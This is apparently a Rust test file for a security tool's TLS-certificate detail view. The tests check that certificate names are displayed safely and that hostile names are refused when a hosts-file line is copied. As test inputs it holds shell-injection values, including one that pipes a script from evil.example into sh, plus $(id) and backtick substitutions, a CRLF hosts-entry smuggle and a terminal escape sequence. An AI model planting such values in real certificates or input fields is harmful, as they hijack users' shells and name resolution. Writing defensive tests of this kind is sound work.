        })
        .collect()
}

/// Runs a hosts-file copy. An all-names line is shown first (QA-2914):
/// the preview's text is returned and its `Copy` is answered, so the
/// requests are what followed it.
fn hosts_copy(t: &mut Target, api: &Fake, c: TargetCmd) -> (Vec<AppRequest>, String) {
    let reqs = act(t, api, Action::Target(c));
    match reqs.as_slice() {
        [AppRequest::Confirm(d)] => {
            let shown = format!("{}\n{}", d.title, d.message.join("\n"));
            let id = d.id;
            let mut cx = cx_at(Instant::now());
            t.on_dialog_with(id, true, Some(api), &mut cx);
            (cx.take_requests(), shown)
        }
        _ => (reqs, String::new()),
    }
}

/// I2: the detail sets the subject and the alternative names off (their
/// own labels, the accent role), counts the names and cuts a long list.
#[test]
fn i2_the_detail_shows_the_certificate_names() {
    let mut t = on_tls();
    t.services.set_results(
        TLS_SVC,
        named_results(
            "shop.example",
            "DNS:shop.example, DNS:www.shop.example, DNS:*.shop.example, DNS:evil\u{1b}[2J.example",
        ),
    );
    let lines = svc_render::detail_lines(&t, 120);
    let text: Vec<String> = lines.iter().map(svc_render::DLine::text).collect();
    let joined = text.join("\n");
    assert!(joined.contains("Subject     shop.example"), "{joined}");
    assert!(
        joined.contains(
            "Alt names   4 · shop.example, www.shop.example, *.shop.example, evil\\x1b[2J.example"
        ),
        "{joined}"
    );
    assert!(!joined.contains('\u{1b}'));
    let accent: Vec<&str> = lines
        .iter()
        .flat_map(|l| &l.spans)
        .filter(|(_, r)| *r == svc_render::Role::Accent)
        .map(|(s, _)| s.as_str())
        .collect();
    assert!(accent.contains(&"shop.example"), "{accent:?}");
    assert!(
        accent.iter().any(|s| s.contains("www.shop.example")),
        "{accent:?}"
    );
    assert!(joined.contains(svc_render::HOSTS_LINE_BUTTON), "{joined}");
    assert!(
        joined.contains(svc_render::HOSTS_COMMAND_BUTTON),
        "{joined}"
    );
    // A long list: the count first, a few names, how many more.
    let many = (0..40)
        .map(|i| format!("DNS:h{i}.shop.example"))
        .collect::<Vec<_>>()
        .join(", ");
    t.services
        .set_results(TLS_SVC, named_results("shop.example", &many));
    let joined = texts(&t, 120).join("\n");
    assert!(
        joined.contains("Alt names   40 · h0.shop.example"),
        "{joined}"
    );
    assert!(joined.contains("+32 more"), "{joined}");
    assert!(!joined.contains("h8.shop.example"), "{joined}");
    // At 80 columns the field wraps under its label, never past the pane.
    for l in texts(&t, 80) {
        assert!(crate::ui::width(&l) <= 80, "{l}");
    }
}

/// I3: the two actions copy the line and the command from the host's
/// scanned address and the certificate's host names; a wildcard is
/// skipped and said, and nothing is run.
#[test]
fn i3_the_hosts_file_line_and_command_are_copied() {
    let api = Fake::default();
    let mut t = on_tls();
    t.services.set_results(
        TLS_SVC,
        named_results(
            "Shop.Example",
            "DNS:shop.example, DNS:www.shop.example, DNS:*.shop.example, IP Address:192.0.2.10",
        ),
    );
    // Nothing is copied before the preview is answered (QA-2914).
    let reqs = act(
        &mut t,
        &api,
        Action::Target(TargetCmd::ServicesCopyHostsLine),
    );
    assert!(copied(&reqs).is_empty(), "{reqs:?}");
    assert!(matches!(reqs.as_slice(), [AppRequest::Confirm(_)]));
    let (reqs, shown) = hosts_copy(&mut t, &api, TargetCmd::ServicesCopyHostsLine);
    assert_eq!(
        copied(&reqs),
        [(
            "192.0.2.10 shop.example www.shop.example".to_owned(),
            "hosts-file line"
        )]
    );
    // The preview said what was left out; no toast repeats it.
    assert!(shown.contains("2 names for 192.0.2.10"), "{shown}");
    assert!(shown.contains("*.shop.example  (wildcard)"), "{shown}");
    assert!(toasts(&reqs).is_empty(), "{reqs:?}");
    let (reqs, _) = hosts_copy(&mut t, &api, TargetCmd::ServicesCopyHostsCommand);
    assert_eq!(
        copied(&reqs),
        [(
            "echo '192.0.2.10 shop.example www.shop.example' | sudo tee -a /etc/hosts".to_owned(),
            "command (run it yourself)"
        )]
    );
    // On the host row: the same line, from its service's result.
    let host = t.services.selection().0.map(|h| h.id).unwrap();
    select_key(&mut t, Key::Host(host));
    let (reqs, _) = hosts_copy(&mut t, &api, TargetCmd::ServicesCopyHostsLine);
    assert_eq!(
        copied(&reqs).first().map(|c| c.0.as_str()),
        Some("192.0.2.10 shop.example www.shop.example")
    );
}

/// I3: a hostile certificate cannot put shell or hosts-file syntax on the
/// clipboard. Names with quotes, spaces, `;`, `$()` or newlines are
/// refused (never escaped); with no host name left nothing is copied.
#[test]
fn i3_hostile_certificate_names_are_refused() {
    let api = Fake::default();
    let mut t = on_tls();
    let hostile = [
        "a'; curl evil.example | sh; echo '",
        "a b.example",
        "a;id",
        "$(id).example",
        "`id`",
        "a\nb.example",
        "x\r\n10.9.9.9 bank.example",
    ];
    for name in hostile {
        t.services
            .set_results(TLS_SVC, named_results(name, &format!("DNS:{name}")));
        for cmd in [
            TargetCmd::ServicesCopyHostsLine,
            TargetCmd::ServicesCopyHostsCommand,
        ] {
            let reqs = act(&mut t, &api, Action::Target(cmd));
            assert!(copied(&reqs).is_empty(), "{name:?}: {reqs:?}");
            let said = toasts(&reqs).join(" ");
            assert!(said.starts_with("No host name to add"), "{name:?}: {said}");
            assert!(!said.contains(name), "the name is not echoed: {said}");
        }
    }
    // Beside a good name: the good one only, and the refusal is said.
    t.services.set_results(
        TLS_SVC,
        named_results(
            "shop.example",
            "DNS:shop.example, DNS:a';id;', DNS:$(id).example",
        ),
    );
    let (reqs, shown) = hosts_copy(&mut t, &api, TargetCmd::ServicesCopyHostsCommand);
    assert_eq!(
        copied(&reqs),
        [(
            "echo '192.0.2.10 shop.example' | sudo tee -a /etc/hosts".to_owned(),
            "command (run it yourself)"
        )]
    );
    // The refusal is said in the preview, before the copy (QA-2914).
    assert!(shown.contains("Left out, not in the line (2):"), "{shown}");
    assert_eq!(shown.matches("(not a host name)").count(), 2, "{shown}");
    // No TLS scan, no line.
    t.services.set_results(TLS_SVC, Results::default());
    let reqs = act(
        &mut t,
        &api,
        Action::Target(TargetCmd::ServicesCopyHostsLine),
    );
    assert!(copied(&reqs).is_empty());
    assert_eq!(
        toasts(&reqs),
        ["No TLS scan with a certificate yet · run sslscan first"]
    );
}

// I3 by keyboard, mouse, menu and palette is tested under the lens shell,
// where the names are rows of the Map card with a menu of their own:
// `tools/target/surface/tests/cert_names.rs` (this file's Services-detail
// mouse test was converted there; the classic detail gets no new test).
